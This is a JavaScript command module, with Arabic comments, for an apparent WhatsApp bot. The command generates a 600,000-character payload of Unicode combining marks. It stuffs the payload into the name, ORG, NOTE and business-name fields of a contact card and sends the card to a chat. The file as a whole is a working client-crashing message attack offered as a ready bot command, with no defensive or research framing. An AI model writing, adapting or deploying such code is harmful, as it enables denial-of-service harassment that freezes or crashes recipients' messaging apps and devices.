/**
 * @file src/commands/testo.js
 * @description أمر .تستو لإرسال بطاقة جهة اتصال واحدة بحمولة 600,000 حرف من محارف الدمج
 */

const FOOTER = `*❃⋅━̊━̊━̊---━̊━̊━̊━̊❄️━̊━̊━̊━̊━̊━̊━̊⋅❃*\n\`❄️ 𝑨𝒍𝒗𝒂𝒓𝒊𝒂\``;
const ZALGO_LENGTH = 600000;

const ZALGO_MARKS = [
    '\u0300', '\u0301', '\u0302', '\u0303', '\u0304', '\u0305', '\u0306', '\u0307',
    '\u0308', '\u0309', '\u030a', '\u030b', '\u030c', '\u030d', '\u030e', '\u030f',
    '\u0310', '\u0311', '\u0312', '\u0313', '\u0314', '\u0315', '\u0316', '\u0317',
    '\u0318', '\u0319', '\u031a', '\u031b', '\u031c', '\u031d', '\u031e', '\u031f',
    '\u0320', '\u0321', '\u0322', '\u0323', '\u0324', '\u0325', '\u0326', '\u0327',
    '\u0328', '\u0329', '\u032a', '\u032b', '\u032c', '\u032d', '\u032e', '\u032f',
    '\u0330', '\u0331', '\u0332', '\u0333', '\u0334', '\u0335', '\u0336', '\u0337',
    '\u0338', '\u0339', '\u033a', '\u033b', '\u033c', '\u033d', '\u033e', '\u033f'
];

function generateZalgoPayload(baseChar = '❄', length = ZALGO_LENGTH) {
    const total = Math.max(0, Number(length) || 0);
    const marksLen = ZALGO_MARKS.length;
    const step = 4000;
    const parts = [];
    let left = total;

    while (left > 0) {
        const size = Math.min(step, left);
        let block = '';
        for (let i = 0; i < size; i++) {
            block += i % 5 === 0 ? baseChar : ZALGO_MARKS[(i * 7 + left) % marksLen];
        }
        parts.push(block);
        left -= size;
    }

    return parts.join('');
}

function extractQuotedContact(message) {
    const msg = message?.message || {};
    const ctx =
        msg.extendedTextMessage?.contextInfo ||
        msg.imageMessage?.contextInfo ||
        msg.videoMessage?.contextInfo ||
        msg.documentMessage?.contextInfo ||
        msg.contactMessage?.contextInfo ||
        msg.contactsArrayMessage?.contextInfo ||
        null;

    const quoted = ctx?.quotedMessage;
    if (quoted) {
        if (Array.isArray(quoted.contactsArrayMessage?.contacts) && quoted.contactsArrayMessage.contacts.length > 0) {
            return quoted.contactsArrayMessage.contacts[0];
        }
        if (quoted.contactMessage) {
            return quoted.contactMessage;
        }
    }

    return msg.contactMessage || null;
}

function buildLoadedSingleVcard(rawVcard, displayName, payload) {
    const clean = String(payload || '').replace(/[\r\n]+/g, '');
    const part1 = clean.slice(0, Math.floor(clean.length / 3));
    const part2 = clean.slice(Math.floor(clean.length / 3), Math.floor((clean.length * 2) / 3));
    const part3 = clean.slice(Math.floor((clean.length * 2) / 3));

    if (rawVcard && typeof rawVcard === 'string') {
        const base = rawVcard.replace(/END:VCARD\s*$/i, '').trim();
        return `${base}\r\nORG:${part1}\r\nNOTE:${part2}\r\nX-WA-BIZ-NAME:${part3}\r\nEND:VCARD`;
    }

    return [
        'BEGIN:VCARD',
        'VERSION:3.0',
        `FN:${displayName}`,
        `N:${displayName};;;;`,
        'TEL;TYPE=CELL:+0000000000',
        `ORG:${part1}`,
        `NOTE:${part2}`,
        `X-WA-BIZ-NAME:${part3}`,
        'END:VCARD'
    ].join('\r\n');
}

export async function testoCommand(ctx) {
    const { sock, message, jid, reply } = ctx;
    const chatId = jid || message?.key?.remoteJid;
    if (!chatId || !sock?.sendMessage) return;

    const sendMsg = async (text) => {
        if (typeof reply === 'function') {
            await reply(text);
        } else {
            await sock.sendMessage(chatId, { text }, message?.key ? { quoted: message } : {});
        }
    };

    try {
        if (message?.key) {
            await sock.sendMessage(chatId, { react: { text: '💥', key: message.key } }).catch(() => {});
        }

        const base = extractQuotedContact(message);
        const baseName = String(base?.displayName || '❄ 𝑨𝒍𝒗𝒂𝒓𝒊𝒂 ❄').replace(/[\r\n]+/g, ' ');
        const payload = generateZalgoPayload('❄', ZALGO_LENGTH);
        const loadedName = `${baseName} ${payload}`;
        const vcard = buildLoadedSingleVcard(base?.vcard, loadedName, payload);

        const singleCard = {
            displayName: loadedName,
            vcard
        };

        const quoteOpts = message?.key ? { quoted: message } : {};

        await sock.sendMessage(
            chatId,
            {
                contacts: {
                    displayName: loadedName,
                    contacts: [singleCard]
                }
            },
            quoteOpts
        );
    } catch (err) {
        const reason = err?.message || 'حدث خطأ أثناء إرسال البطاقة';
        await sendMsg(`❌ تعذّر تنفيذ أمر تستو (${reason}).\n\n${FOOTER}`);
    }
}

export default {
    name: 'تستو',
    command: ['تستو'],
    category: 'tools',
    description: 'إرسال بطاقة جهة اتصال واحدة بحمولة 600,000 حرف من محارف الدمج',
    handler: testoCommand
};
